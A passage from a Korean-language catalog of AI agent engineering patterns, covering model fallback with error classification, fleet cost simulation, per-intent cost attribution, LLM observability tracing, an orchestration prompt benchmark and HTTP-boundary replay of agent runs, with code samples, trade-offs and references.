  if (message.includes("context window") || message.includes("context length")) return "context_overflow";

  return null;
}
```

```typescript
function isUserAbort(err: unknown): boolean {
  // Only treat explicit AbortError names as user aborts
  // Message-based checks (e.g., "aborted") can mask timeouts
  if (!err || typeof err !== "object") return false;
  const name = "name" in err ? String(err.name) : "";
  return name === "AbortError" && !isTimeoutError(err);
}
```

```yaml
agents:
  defaults:
    model:
      primary: "anthropic/claude-sonnet-4-20250514"
      fallbacks:
        - "openai/gpt-4o"
        - "google/gemini-2.0-flash"
```

### Problem

AI 모델 요청은 다양하고 불투명한 이유로 실패함. 단순 재시도 로직은 backoff 재시도가 유효한 일시적 실패(timeout, rate limit), 재시도가 소용없는 의미적 실패(auth, billing), 재시도가 자원을 낭비하고 사용자를 불편하게 하는 사용자 중단을 구분하지 못함. 여러 모델이나 provider를 쓰는 에이전트는 실패 의미를 존중하고 재시도 루프를 피하며 명확한 진단을 주는 fallback 전략이 필요함.

### Solution

의미 기반 오류 분류와 fallback 체인을 결합함. 각 실패를 timeout, rate_limit, auth, billing, format, context_overflow 같은 reason 타입으로 분류하고, provider별 오류 코드를 공통 타입으로 매핑함. timeout과 rate_limit은 체인의 다음 모델로 재시도하고, auth와 billing은 즉시 실패하며, format과 context_overflow는 요청을 조정해 재시도할 수 있음. 사용자 중단(AbortError)은 timeout에 의한 중단과 구분해 즉시 rethrow함. 요청마다 순서 있는 {provider, model} 후보 체인을 설정하고, provider별 allowlist와 cooldown 추적으로 호환되지 않는 모델로의 fallback을 막음. 실패한 각 시도는 오류, reason, status code, provider/model과 함께 기록해 디버깅에 씀.

### When to use

- 에이전트가 여러 provider나 여러 모델을 호출함
- timeout과 rate limit이 요청을 중단시킴
- 무작정 재시도하면 auth나 billing 오류에 호출을 낭비함

### Avoid when

- 대체 provider가 없는 단일 모델
- 하위 파싱이 모델 간 출력 차이를 처리하지 못함
- 실패한 시도로 생기는 추가 지연과 API 비용을 받아들일 수 없음

### Trade-offs: Pros

- 복원력: 일시적 실패(timeout, rate limit)가 에이전트를 막지 않음
- 비용 최적화: 프리미엄 모델을 쓸 수 없을 때 더 싼 모델로 fallback함
- 명확한 진단: 시도 기록으로 어떤 모델이 왜 실패했는지 보임
- 사용자 중단 존중: 사용자 취소와 timeout을 구분해 불필요한 fallback을 피함

### Trade-offs: Cons

- 지연 증가: 실패한 시도마다 성공 전 왕복 시간이 늘어남
- 출력 불일치: 모델마다 응답이 달라 하위 파싱에 영향을 줌
- 비용 누적: 논리적 요청 하나에 여러 API 비용이 생길 수 있음
- 복잡한 설정: allowlist, 체인, provider별 동작 관리가 운영 부담을 늘림

### How to use it

1. **fallback chain 정의**: 사용 사례별(코딩 vs. 일반 채팅)로 대체 모델의 순서 목록을 지정해요.
2. **allowlist 설정**: 요청 형식을 지원하는 모델로만 fallback을 제한해요(예: 이미지 모델만).
3. **오류 분류**: 일관된 처리를 위해 provider별 오류 코드를 의미 있는 사유로 매핑해요.
4. **시도 추적**: 관찰 가능성을 위해 각 fallback 시도를 provider, model, error, reason과 함께 기록해요.
5. **소진 처리**: 모든 후보가 실패하면, 오류 메시지를 모아서 조치할 수 있는 피드백을 줘요.

**피해야 할 함정:**

- **과도한 fallback**: fallback chain이 너무 많으면 실패가 여러 provider로 연쇄해서 퍼질 수 있어요. thundering herd 문제를 막으려면 jitter가 있는 exponential backoff를 써요.
- **의미 불일치**: fallback 모델은 기능(vision, tools)이 다를 수 있어요. 필요한 기능으로 걸러요.
- **조용한 실패**: 일부 오류(`format`)는 요청이 호환되지 않음을 뜻해요. fallback도 똑같이 실패할 수 있어요.

### References

- [OpenClaw model-fallback-runner.ts](https://github.com/openclaw/openclaw/blob/main/src/agents/model-fallback-runner.ts) - 폴백 오케스트레이션 (`runWithModelFallback`)
- Michael Nygard의 [Release It!](https://www.pragmaticprogrammer.com/titles/mnee2) (2007) - Circuit Breaker 패턴의 기초
- [OpenClaw failover-error.ts](https://github.com/openclaw/openclaw/blob/main/src/agents/failover-error.ts) - 오류 분류 래퍼
- [OpenClaw classification-rules.ts](https://github.com/openclaw/openclaw/blob/main/src/agents/failover/classification-rules.ts) - 결제, rate limit, overflow 신호의 원인 분류 규칙
- [LiteLLM routing](https://docs.litellm.ai/docs/routing) - 독립 구현: 라우터 cooldown, 재시도, 제공자 failover
- 관련: 신뢰성 패턴은 [Extended Coherence Work Sessions](https://app.notion.com/patterns/extended-coherence-work-sessions)를 참고해요

---

## Fleet Cost Simulation Before Dispatch

`fleet-cost-simulation-before-dispatch` · [View Original →](https://agentic-patterns.com/patterns/fleet-cost-simulation-before-dispatch/)

> 실제 비용을 쓰기 전에 에이전트 fleet의 예산, 우선순위, 실패 복구 정책을 결정적 시나리오로 재생함. 그래서 starvation과 예산 소진 판정을 프로덕션이 아니라 CI에서 받음.

### Diagrams & Code

```javascript
for scenario in [baseline, stress, starvation, deadline, token_bucket]:
    result = simulate(fleet_policy, scenario, seed=fixed)
    report = evaluate(result)   # per-agent dispatch/complete/degrade/reject,
                                # per-resource consumed/remaining/utilization
    if report.verdict == FAIL:   # e.g. Status: STARVED, background tier got 0 dispatches
        tune(fleet_policy, budget)   # before production, not after
```

### Problem

에이전트 fleet은 tokens, API calls, dollars라는 세 가지 부족한 자원을 쓰지만, 작업 비용은 실행 후에만 알 수 있음. 작업 도중 예산이 소진되면 돈을 이미 쓴 뒤에 작업 절반이 중단됨. strict_priority 정책은 부하 상황에서 background 에이전트를 무기한 굶길 수 있음. retry/abort/degrade/fallback 규칙은 실제 자원 상한에서 거의 테스트하지 않아서, 첫 quota 장애가 첫 테스트가 됨.

### Solution

fleet 정책과 프로덕션 사이에 결정적 시뮬레이터를 둠. 자원 예산, 에이전트 tier, 공정성 정책, 실패 복구 동작을 모델링함. baseline, stress, starvation, deadline, token-bucket 시나리오를 재생하고, 실제 작업을 보내기 전에 판정을 읽음. tokens, api_calls, dollars를 따로 추적하고, critical부터 best_effort까지의 tier와 fifo, strict_priority, weighted_fair, deadline_aware 정책을 조합해 effective priority를 계산함. 고정 seed로 실패를 재현해 수정을 증명함. 판정이 FAIL이면 프로덕션 전에 정책과 예산을 조정함.

### When to use

- 에이전트 fleet이 느리게 갱신되거나 갱신되지 않는 공유 자원 예산(tokens, API calls, dollars)을 씀
- 우선순위와 공정성 정책이 코드 리뷰에서는 맞아 보이지만 부하가 걸리면 낮은 tier를 굶김
- 프로덕션의 예산 소진은 비싸고 시끄럽지만, 같은 부하를 시뮬레이터에서 재생하면 싸고 조용함

### Avoid when

- 큐가 없고 요청당 단순 비용 상한만 있는 단일 에이전트
- 비용 분포를 알 수 없는 워크로드. 이 경우 시뮬레이션은 입력한 가정을 다시 말할 뿐임

### Trade-offs: Pros

- 가장 비싼 예산 버그 발견 방법(프로덕션)을 가장 싼 방법(결정적 재생)으로 바꿈
- 우선순위 정책의 공정성을 리뷰의 주장이 아니라 테스트 가능한 속성으로 만듦
- 고정 seed로 재현 가능한 실패를 만들어 수정을 검증할 수 있음

### Trade-offs: Cons

- 판정은 워크로드 모델만큼만 정확함. 비용 모델이 현실과 멀면 거짓 확신을 줄 수 있음
- 시나리오 유지에 계속 비용이 듦. 오래된 시나리오는 조용히 실제 워크로드를 대표하지 못하게 됨
- 에이전트가 아니라 정책을 검증함. 자기 사용량을 잘못 보고하는 에이전트는 시뮬레이터에서 보이지 않음

### How to use it

- **언제:** 여러 에이전트를 공유 예산으로 실행할 때, 우선순위/공정성 정책을 바꾸려고 할 때, 또는 새 워크로드에 맞게 tier 예산의 크기를 정할 때 써요.
- **사전 조건:** 대략적인 task별 비용 모델(tier별, task당 토큰 또는 달러)과 fleet의 실제 tier 구조가 필요해요. 모델은 거칠어도 돼요. 틀렸지만 그럴듯한 모델이면 보통 starvation 같은 구조적 버그를 드러내기에 충분해요.
- **구현 메모:**
  - 우선순위 정책, tier 표, 예산 값이 바뀔 때마다 CI에서 시나리오 묶음을 실행해요. 시뮬레이터는 충분히 빨라서 unit test 의존성처럼 다룰 수 있어요.
  - `STARVED` 판정은 노이즈가 아니라 정책의 발견으로 다뤄요. 시뮬레이션에서 굶는 tier는 프로덕션에서도 굶는 tier이고, 프로덕션에서는 더 잘 안 보여요.
  - 시나리오는 일부러 공격적으로 유지해요(예산 부족, 몰려서 들어오는 요청). 기준 시나리오만 있는 묶음은 항상 통과만 해요.

### Evidence

- **근거 등급:** `low`
- **가장 가치 있는 발견:**
  - 결정적 이산 사건 시뮬레이션은 스케줄러와 큐 정책을 검증하는 표준 도구예요. 이를 에이전트 fleet에 쓰는 것은 성숙한 기법을 그대로 옮긴 것이고, 새로운 주장이 아니에요.
  - 시뮬레이터의 starvation 실행은 정책 실패를 올바르게 드러냈어요(`strict_priority`에서 background tier가 4번 거절 중 0번 dispatch를 받음). 같은 정책을 코드 리뷰로만 보면 통과했을 거예요.
- **검증되지 않음 / 불명확:** 시뮬레이션은 정책 로직을 실제 운영 트래픽이 아니라, 직접 작성한 workload 모델에 대해 검증해요. workload 분포가 task 비용이나 도착률을 잘못 추정하면, 판정은 확신 있게 틀려요. 바로 이 이유로 근거 등급에 상한을 두었어요.

### References

- 참조 구현: [agent-budget-simulator](https://github.com/Retsumdk/agent-budget-simulator). 결정적(deterministic) TypeScript 시나리오 시뮬레이터예요. clone해서 바로 실행할 수 있고, MIT 라이선스예요(기여자 소유, 공개함).
- Shreedhar, M. & Varghese, G., "Efficient Fair Queuing using Deficit Round Robin" (SIGCOMM '95). weighted-fair 정책의 바탕이 되는 공정성 규칙이에요.
- Kleppmann, M., *Designing Data-Intensive Applications*. backpressure와 load-shedding을 다뤄요(Ch. 9).
- 이 카탈로그의 관련 패턴: [Budget-Aware Model Routing with Hard Cost Caps](https://budget-aware-model-routing-with-hard-cost-caps.md/). 비용 상한 안에서 요청마다 모델을 골라요. fleet 수준의 dispatch 전 시뮬레이션을 보완해요.

---

## Intent-Level Cost Attribution

`intent-level-cost-attribution` · [View Original →](https://agentic-patterns.com/patterns/intent-level-cost-attribution/)

> 모든 LLM 호출을 호출 시점에 그 호출을 일으킨 projectId/intentId/user 키에 기록함. 그래서 비용을 불투명한 총액이 아니라 작업 단위로 조회하고 통제함.

### Diagrams & Code

```javascript
on_model_call(agent, model, input_tokens, output_tokens, intent, project, user):
    cost = price(model, input_tokens, output_tokens)
    ledger.append({
      model, tokens, cost,
      projectId: project, intentId: intent, userId: user,
      metadata, timestamp
    })   # atomic write

when budget_question_arises:
    report(by="intent")   # find the top spenders by work item
    report(by="user")     # separate fleet load from individual demand
```

### Problem

에이전트 fleet은 LLM 예산을 계속, 불투명하게 씀. 청구액이 급증하거나 예산 상한에 걸리면 운영자는 얼마를 썼는지는 알지만 어떤 작업이 원인인지는 모름. 일일 총액은 지출이 잘못된 retry loop, 한 사용자의 비정상 사용, 조용히 커진 특정 intent, fleet 전체의 기본 부하 중 어디서 왔는지 숨김.

### Solution

모든 모델 호출을 호출 시점에 원인 intent에 귀속함. 각 사용 기록은 projectId, intentId, userId 세 부분의 attribution 키와 model, token 수, 선택적 metadata를 가짐. 비용은 모델별 가격으로 기록 시점에 계산함. Tracker가 사용 이벤트를 가격이 붙은 비용 기록으로 바꾸고, Storage가 atomic write로 ledger를 보호함. Reporting API는 project, intent, user별 집계를 제공하고, CLI는 서버 시작과 리포트 생성을 담당함. attribution 키를 필수로 두어 귀속되지 않은 지출이 숨지 못하게 함.

### When to use

- 여러 에이전트, 사용자, intent가 하나의 모델 예산을 공유하고 누군가 지출을 설명해야 함
- 예산 상한이 있거나 계획 중이고, 모든 작업을 똑같이 제한하지 않고 비싼 특정 작업에 적용해야 함
- prompt, model, workflow 변경 후 비용 회귀를 원인 intent로 좁혀야 함

### Avoid when

- 사용자 한 명, 에이전트 하나, 예산 통제 없음. 일일 총액으로 충분함
- 호출 지점이 intent나 project를 지정할 수 없고, orchestration 계층에 attribution 키를 전달하기 어려움

### Trade-offs: Pros

- 불투명한 총액을 조회 가능한 ledger로 바꿈. 비용 질문이 조사가 아니라 조회가 됨
- 비싼 특정 intent를 상한, 제한, 리팩터링하는 표적 비용 통제가 가능함
- 호출 시점 기록은 사후 재구성으로 복구할 수 없는 intent를 보존함

### Trade-offs: Cons

- 계측 비용: 모든 호출 지점이 attribution 키를 제공해야 하고, 잘못된 키는 리포트를 조용히 오염시킴
- 짧게 사는 intent가 많으면 attribution cardinality가 폭증함. 유용하려면 집계 설계가 필요함
- ledger 자체가 저장하고 보존해야 할 상태이며, 규모가 커지면 별도 저장 문제가 됨

### How to use it

다음 경우에 이 패턴을 써요:

- 여러 agent, 사용자, intent가 하나의 모델 예산을 함께 쓰고, 누군가 그 비용을 설명해야 할 때.
- 예산 한도가 있을 때(또는 있어야 할 때): 귀속(attribution)은 모든 작업을 똑같이 줄이지 않고 *맞는* 작업에 한도를 걸기 위한 전제 조건이에요.
- 비용 회귀를 진단해야 할 때: prompt, 모델, workflow를 바꾼 뒤 intent별 차이를 보면, 전체 fleet을 bisect하지 않고 회귀 위치를 찾을 수 있어요.

전제 조건: 모델을 호출하는 모든 곳이 자기 intent와 project를 밝힐 수 있어야 해요. 호출 시점에 orchestration 계층을 통해 귀속 키를 전달해야 하고, 이것은 실제로 드는 (한 번만 드는) 계측 비용이에요. 구현 시 고려할 점: 가격표는 모델 가격 변경에 맞춰 최신 상태를 유지해야 해요. agent 둘 이상이 동시에 쓰면 atomic write나 append-only 로그가 중요해져요.

### Evidence

- **근거 등급:** `low`
- **가장 가치 있는 발견:** 실제 운영 중인 비용 관리 시스템(finops 실무, LLM gateway 제품)은 합계만 보고하지 않아요. 이 시스템들은 지출을 워크로드 기준으로 나눠 귀속해요. 호출 시점에 귀속 정보를 기록하면, 사후 청구서 분석에서 정보가 빠지는 재구성 문제를 피할 수 있어요. 참조 구현은 모델별 가격과 원자적 원장 쓰기로 이 패턴을 처음부터 끝까지 보여 줘요.
- **확인되지 않음 / 불명확:** 공개된 에이전트 배포에서 intent 단위 귀속으로 얻은 절감액은 수치로 문서화되어 있지 않아요. intent 종류가 매우 많은 fleet에서 이 패턴의 가치(귀속 오버헤드 대비 얻는 인사이트)는 현장 측정이 필요해요.

### References

- 레퍼런스 구현: [Retsumdk/agent-cost-attribution-api](https://github.com/Retsumdk/agent-cost-attribution-api) — `projectId`/`intentId`/`userId` 기준으로 비용을 나누는 REST + CLI 비용 장부예요. 모델별 가격 책정과 원자적 JSON 저장을 지원해요 (MIT).
- 이 카탈로그의 관련 패턴: [Budget-aware model routing with hard cost caps](https://budget-aware-model-routing-with-hard-cost-caps.md/) — 라우팅 수준의 비용 제어 패턴이에요. 비용 귀속 데이터가 있으면 더 잘 동작해요.

---

## LLM Observability

`llm-observability` · [View Original →](https://agentic-patterns.com/patterns/llm-observability/)

> 에이전트 실행을 LLM observability 플랫폼으로 보내 각 LLM 호출과 도구 사용의 span 수준 trace, 그리고 비용, 지연, 성공률 집계 지표를 얻음.

### Diagrams & Code

```mermaid
graph LR
    A[Agent Run] --> B[Observability SDK]
    B --> C[Span: LLM Call 1]
    B --> D[Span: Tool Use]
    B --> E[Span: LLM Call 2]
    C --> F[Trace UI]
    D --> F
    E --> F
    F --> G[Debug View]

    style F fill:#e8f5e9,stroke:#388e3c,stroke-width:2px
```

```python
from ddtrace import tracer

# Automatically traces LLM calls
@tracer.wrap("agent_workflow")
def run_agent(query):
    result = agent.run(query)
    # Each LLM call, tool use becomes a span
    return result
```

### Problem

에이전트는 비결정성을 가져옴. 같은 입력이 다른 출력을 낼 수 있음. 에이전트가 최적이 아닌 동작을 하면, prompt 모호성 때문이어도 사용자는 버그로 보고함. 이를 디버깅하려면 복잡한 다단계 workflow를 추적해야 하지만, CloudWatch나 Lambda log 같은 표준 logging은 탐색하기 어려움.

### Solution

Datadog LLM Observability, LangSmith 같은 LLM observability 플랫폼을 통합해 에이전트 workflow를 span 수준으로 추적함. raw log를 뒤지지 않고 각 실행 단계를 시각 UI로 봄. 핵심 기능은 span 시각화, 사용자 입력부터 최종 출력까지의 workflow 연결, 비용/지연/성공률 dashboard, 엔지니어가 아닌 사람의 디버깅, event sourcing, OpenTelemetry GenAI와 OpenInference 기반의 vendor 중립 tracing임. 통합 단계는 플랫폼 선택, SDK 설치, workflow/user/environment 태그 설정, 더 넓은 팀에 접근 권한 부여 순서임.

### When to use

- 다단계 에이전트 workflow를 raw log로 디버깅하기 어려움
- 엔지니어가 아닌 사람도 workflow 실행을 살펴봐야 함
- 팀이 실행 전반의 비용, 지연, 성공 지표가 필요함

### Avoid when

- 에이전트 동작이 없는 단순하고 결정적인 도구
- 표준 log로 충분한 단일 단계 작업
- 예산이 observability 비용을 감당하지 못함

### Trade-offs: Pros

- 복잡한 workflow를 시각적으로 탐색해 빠르게 디버깅함
- log 권한 없이 더 넓은 팀이 디버깅할 수 있음. 단, 원래 배포에서는 기술 조직으로 접근을 제한함
- 많은 실행에 걸친 패턴을 집계 지표로 봄
- 실행의 어느 단계든 span 수준으로 자세히 봄

### Trade-offs: Cons

- observability 플랫폼에 vendor 종속됨
- 엔터프라이즈 observability는 비쌀 수 있음
- 지연이 추가됨(보통 작음)
- 가시성과 보안 사이의 접근 제어 균형이 필요함

### How to use it

**통합 단계:**

1. **관측 플랫폼 고르기**: Datadog LLM Observability, LangSmith, Arize 등.
2. **SDK 설치하기**: 에이전트 코드에 추가해요 (보통 1-2줄).
3. **트레이싱 설정하기**: 워크플로, 사용자, 환경에 태그를 달아요.
4. **접근 권한**: 엔지니어뿐만 아니라 더 넓은 팀에 접근 권한을 줘요.

**Datadog 예시:**

(코드는 위 Diagrams & Code에 있어요)

**모범 사례:**

- **모든 것에 태그 달기**: 워크플로 이름, 사용자 ID, 환경 (prod/staging)
- **대시보드에 링크하기**: 채팅에서 관측 UI를 쉽게 찾을 수 있게 해요.
- **접근 공유하기**: 엔지니어링 조직에만 제한하지 마세요. 워크플로를 만드는 사람도 볼 수 있어야 해요.
- **집계 지표 모니터링하기**: 성공률, 지연 시간, 비용을 시간에 따라 추적해요.
- **구조화된 형식 쓰기**: 오래 실행되는 시스템에는 스키마 버전 관리가 있는 JSONL을 써요.
- **쓰기 시점에 집계하기**: 로그 보강은 쿼리할 때가 아니라 수집할 때 해요.

### References

- [Building an internal agent: Logging and debugability](https://lethain.com/agents-logging/) - Will Larson (Imprint, 2025)
- [Monitoring Reasoning Models for Misbehavior and the Risks of Promoting Obfuscation](https://arxiv.org/abs/2503.11926) - OpenAI (2025년 3월). CoT observability의 근거가 되는 추론 모니터링 증거예요.
- [OpenTelemetry GenAI semantic conventions](https://github.com/open-telemetry/semantic-conventions/tree/main/docs/gen-ai) - LLM과 에이전트 호출을 위한 벤더 중립 span 속성이에요 (개발 중).
- [OpenInference](https://github.com/Arize-ai/openinference) - LLM/에이전트 tracing을 위한 오픈 계측 표준이에요.
- [ESAA: Event Sourcing for Autonomous Agents](https://arxiv.org/abs/2602.23193v1) - Elzo Brito dos Santos Filho et al. (2026년 2월)
- [Chain of Thought Monitorability: A Fragile Opportunity](https://arxiv.org/abs/2510.19476) - Korbak et al. (2025년 10월)
- Datadog LLM Observability 문서
- LangSmith 문서
- 관련 패턴: Agent-First Tooling and Logging, Chain-of-Thought Monitoring & Interruption

---

## Orchestration Prompt-Writing Benchmark

`orchestration-prompt-writing-benchmark` · [View Original →](https://agentic-patterns.com/patterns/orchestration-prompt-writing-benchmark/)

> orchestrator가 sub-agent prompt에 올바른 정보 조각을 올바른 역할에 주는지를 최종 작업 성공과 분리해 채점함.

### Diagrams & Code

```mermaid
graph TD
    A[Task + Topology Spec] --> B[Orchestrator LLM]
    B --> C1[Sub-agent Prompt: Role 1]
    B --> C2[Sub-agent Prompt: Role 2]
    B --> C3[Sub-agent Prompt: Role N]
    C1 --> D[Fragment Assignment Scorer]
    C2 --> D
    C3 --> D
    D --> E[Per-topology accuracy / leakage report]
```

### Problem

multi-agent 시스템은 orchestrator가 작업 정보를 sub-agent 역할별로 정확히 나누는 데 의존한다. end-to-end eval과 topology 정의는 이 hand-off 단계가 맞다고 가정하지만 직접 검사하지 않는다. sub-agent는 불완전하거나 범위가 틀린 prompt로도 작업을 어느 정도 해내므로, 더 어려운 작업이나 낯선 topology로 확장할 때까지 orchestration 버그가 숨는다.

### Solution

올바른 sub-agent prompt 작성을 최종 성공과 별개의 기술로 benchmark한다. 1) 작업에 필요한 ground-truth 정보 조각과 각 조각이 필요한 역할을 정의한다. 2) orchestrator LLM이 작업을 분해하고 topology의 모든 역할에 실제 prompt 텍스트를 쓰게 한다. 3) 각 prompt를 recall(필요 조각 수신), leakage(보면 안 되는 조각 차단), assignment accuracy(올바른 역할로 전달) 기준으로 채점한다. 4) topology별로 점수를 집계해 품질이 떨어지는 곳을 찾는다. chain과 star보다 tree나 mesh topology에서 부담이 크다. 이 방식은 hand-off 단계 자체에 대한 unit test에 가깝다.

### When to use

- 고정되거나 변하는 communication topology를 가진 multi-agent 시스템을 만들 때
- orchestrator 실패가 특정 sub-agent 문제인지 잘못된 hand-off prompt 문제인지 구분하기 어려울 때
- end-to-end eval이 이미 있지만 조용한 품질 저하가 계속 보일 때

### Avoid when

- 위임이 없는 single-agent 시스템
- topology가 단순함(sub-agent 하나, 왕복 한 번)

### Trade-offs: Pros

- end-to-end eval이 엉뚱한 sub-agent 탓으로 돌리는 위임 품질 버그를 분리함
- topology별 채점으로 단순 chain/star를 넘어 확장할 때 어디서 품질이 떨어지는지 보여줌
- 확장 비용이 낮음: 새 scenario는 (topology, fragments, ground-truth assignment) 묶음일 뿐임

### Trade-offs: Cons

- scenario마다 ground-truth 조각/역할 배정을 직접 작성해야 하며 새 도메인으로 자동 확장되지 않음
- 단일 benchmark이므로 독립 재현 전까지 절대 점수는 방향 참고용임
- end-to-end eval을 대체하지 못함: 여기서 점수가 좋아도 나쁜 tool이나 모델 때문에 실패할 수 있음

### How to use it

- 멀티 에이전트 시스템을 만들거나 강화할 때 쓰세요. 최종 출력 품질만이 아니라 orchestrator의 *위임 품질*을 검사하는 회귀 테스트 모음이 필요할 때 써요.
- 실제로 쓰는 topology(chain, star, tree, fan-out/fan-in, debate, mesh)마다 시나리오를 몇 개씩 작성하세요. 가치를 얻으려고 모든 topology가 필요하지는 않아요.
- 생성된 sub-agent 프롬프트마다 세 가지를 점수로 매기세요: 필수 조각 재현율(required-fragment recall), 금지 조각 누출(forbidden-fragment leakage), 역할 배정 정확도(role-assignment accuracy).
- 엔드투엔드 workflow eval을 대신하지 말고 함께 실행하세요. 이 방법은 tool-call eval이나 출력 형식 eval과 다른 종류의 버그(잘못된 위임)를 잡아요.
- topology를 바꾸거나 orchestrator 모델을 교체할 때마다 다시 실행하세요.

### Evidence

- **근거 등급:** `low`. 작성 시점에 이 근거는 벤치마크 논문 1편뿐이에요. 아직 독립적인 재현 결과가 없어요.
- **가장 가치 있는 발견:** 고정된 topology 하나 대신 topology 변화를 중심으로 eval을 만들면, 고정 topology eval suite가 놓치는 실패 유형이 드러나요. fragment 할당 품질이 topology마다 고르지 않게 달라져요.
- **검증되지 않음 / 불분명:** 벤치마크 성능이 실제 운영 시스템의 end-to-end 작업 성공을 얼마나 잘 예측하는지 알 수 없어요. 논문이 보고한 시나리오와 topology 밖으로 일반화되는지 아직 독립적으로 확인하지 않았어요. 수치를 인용하기 전에 원문에서 현재 수치를 확인하세요.

### References

- Sun, Y. et al. *PerspectiveGap: A Benchmark for Multi-Agent Orchestration Prompting*. arXiv:2606.08878. 코드: [https://github.com/WhymustIhaveaname/PerspectiveGap](https://github.com/WhymustIhaveaname/PerspectiveGap).
- 관련: [Declarative Multi-Agent Topology Definition](https://declarative-multi-agent-topology-definition.md/) — 이 패턴이 프롬프트 hand-off를 테스트하는 대상인 에이전트 그래프를 정의해요.
- 관련: [Subject Hygiene for Task Delegation](https://subject-hygiene.md/) — 작업 subject의 추적성을 다뤄요. 이 패턴은 그 대신 위임 자체에 담긴 정보 내용이 맞는지 테스트해요.
- 관련: [Workflow Evals with Mocked Tools](https://workflow-evals-with-mocked-tools.md/) — 보완하는 평가 관점이에요(도구 호출의 정확성 vs. 위임 프롬프트의 정확성).
- 관련: [Sub-Agent Spawning](https://sub-agent-spawning.md/) — 메인 에이전트가 이 패턴이 점수를 매기는 서브 에이전트 호출을 어떻게 만드는지 설명해요. 이 패턴은 그 호출에 실제로 맞는 정보가 담겼는지 확인해요.
- FIPA. "FIPA ACL Communicative Act Library Specification." 2002 — 구조화된 에이전트 간 통신의 이론적 기반이에요. 이 벤치마크는 이것을 측정할 수 있는 점수로 구현해요.

---

## Out-of-Process Provider-Boundary Replay

`out-of-process-provider-boundary-replay` · [View Original →](https://agentic-patterns.com/patterns/out-of-process-provider-boundary-replay/)

> agent 실행을 프로세스 밖에서 모델 provider HTTP 경계에서 기록하고, 그 바이트를 다시 제공해 provider 호출 없이 agent가 자기 로직을 재실행하게 함.

### Diagrams & Code

```text
record:  agent ──HTTP──▶ [proxy: forward + store] ──▶ provider
replay:  agent ──HTTP──▶ [proxy: match + serve from trace]     ✗ provider
```

### Problem

agent 세션은 재현 비용이 크다. 재실행은 토큰과 네트워크가 필요하고 모델이 같은 선택을 다시 한다는 보장이 없다. 보통의 해결책인 framework instrumentation은 framework마다 따로 필요하고, 실제 트래픽이 아닌 해석된 객체를 기록하며, 예상하지 못한 필드를 놓치고, 테스트 대상 프로그램 자체를 바꾼다.

### Solution

한 층 아래, 한 프로세스 밖인 agent와 모델 provider 사이 HTTP 경계에서 agent가 모르는 proxy로 기록한다. 1) agent를 child process로 실행하고 그 프로세스에만 OPENAI_BASE_URL, ANTHROPIC_BASE_URL 같은 origin 변수를 설정한다. 2) streaming frame과 tool-call 인자를 포함해 request와 response를 원본 바이트 그대로 저장한다. 3) 기록 전 working tree, tool fixture, 설정을 복원하고 일회용 sandbox에서 proxy를 replay 모드로 두어 같은 명령을 다시 실행한다. agent는 자기 로직과 tool dispatch를 실행하고 provider 응답만 trace에서 온다. 4) 재생 request가 바이트 단위로 다르면 숨기지 않고 차이를 보고한다. strict regression 모드에서는 불일치나 누락 시 provider fallback 없이 중단한다.

### When to use

- agent 재실행이 비싸거나 느릴 때
- 버그가 unit test가 아닌 전체 세션에서만 재현될 때
- framework가 직접 만든 instrumentation보다 빨리 바뀔 때

### Avoid when

- agent가 live 모델에 닿아야 할 때(예: prompt 변경 테스트)
- 실행의 tool call이 파괴적이고 sandbox가 없을 때
- provider 트래픽이 프로세스 밖으로 나가지 않을 때(모델 내장 또는 in-process stub)

### Trade-offs: Pros

- 작성하거나 유지할 instrumentation이 없고 agent 코드가 그대로임
- 아무도 모델링하지 않은 필드까지 실제 전송 내용을 기록함
- replay는 비용과 key가 필요 없어 CI와 버그 리포트에 적합함
- 구조상 framework와 무관함

### Trade-offs: Cons

- provider egress 차단은 sandbox가 아님: agent는 기록된 tool call을 실제로 실행하므로 curl 같은 tool은 다시 네트워크에 접근함
- prompt 내부의 비결정성(timestamp, 절대 경로, session id)이 divergence로 나타나므로 숨기지 않는 대응책이 필요함
- origin이 내장되었거나 인증서를 pin하는 client는 사용자가 신뢰하는 TLS intercept 없이는 다룰 수 없음
- trace는 전체 대화 기록이므로 기록한 대화만큼 민감함

### How to use it

**이럴 때 써요:** 다른 사람에게 넘길 수 있는 실행이 필요할 때, CI에서 비용 없이 도는 회귀 테스트가 필요할 때, API key가 없는 머신에서도 재현되는 버그 리포트가 필요할 때 써요.

**적용 방법:**

- 클라이언트가 실제로 환경 변수에서 origin을 읽는지 확인해요. 일부 SDK는 생성자 인자만 따르고, 일부는 origin을 코드에 컴파일해 넣어요. 이런 경우에는 신뢰하는 로컬 CA를 쓰는 TLS 가로채기 프록시가 필요해요. 아니면 이 방법으로는 아예 캡처할 수 없어요.
- *실제로 쓰는 형태*를 녹화해요: 스트리밍 SSE, tool call, 채팅이 아닌 모든 endpoint. 단순한 completion 하나로만 검증한 harness는 증명한 것이 거의 없어요.
- 녹화 전에 처음 작업 트리와 관련 도구 입력을 캡처하고, 녹화 후에는 결과 diff를 캡처해요. 리플레이할 때마다 처음 스냅샷을 복원해요. 최종 상태 스냅샷만으로는 실행을 재현할 수 없어요. 실시간 도구 응답, 시계, 그 밖에 통제하지 않는 입력은 여전히 결정성을 제한해요.
- 나갈 때가 아니라 들어올 때 민감 정보를 가려요. trace 파일에 들어간 API key는 이미 유출된 것이에요.

### Evidence

- **근거 등급:** `medium`
- **가장 중요한 발견:**
  - 작성자의 도구 외에도 독립 구현이 있어요. [Deterministic Replay for AI Agent Systems](https://arxiv.org/abs/2607.16200) (2026)는 같은 아이디어를 학술적으로 제시해요. [culpa](https://github.com/AnshKanyadi/culpa)와 [mock-server's AI traffic inspection](https://www.mock-server.com/mock_server/ai_traffic_inspection.html)은 실제 환경에서 에이전트 트래픽을 기록하고 재생해요.
  - 계측(instrumentation)이 일반화되지 않는 곳에서도 이 경계는 일반화돼요. 같은 프록시가 다른 언어로 쓴 에이전트 프레임워크도 캡처해요. 프록시가 거는 대상이 API가 아니라 HTTP이기 때문이에요.
  - 바이트 단위 매칭이 재생을 반증 가능하게 만들어요. 하네스가 비교 전에 요청을 정규화하면, 정확한 일치와 우연한 일치를 구별할 수 없어요.
  - 재생 중에 provider로 나가는 트래픽을 막으면, 빠진 기록을 실시간 응답이 몰래 대신하지 않는지 확인할 수 있어요. 로컬 mock origin을 멈추는 것은 추가 확인 하나일 뿐이에요. 이것은 요청이 호스팅된 provider에 닿을 수 없다는 증명이 아니에요.
- **검증되지 않음 / 불명확:** provider 트래픽이 한 연결에서 무관한 트래픽과 다중화된 에이전트, 그리고 인증서를 고정(pinning)하는 클라이언트에 이 방식이 어디까지 적용되는지는 알 수 없어요.

### References

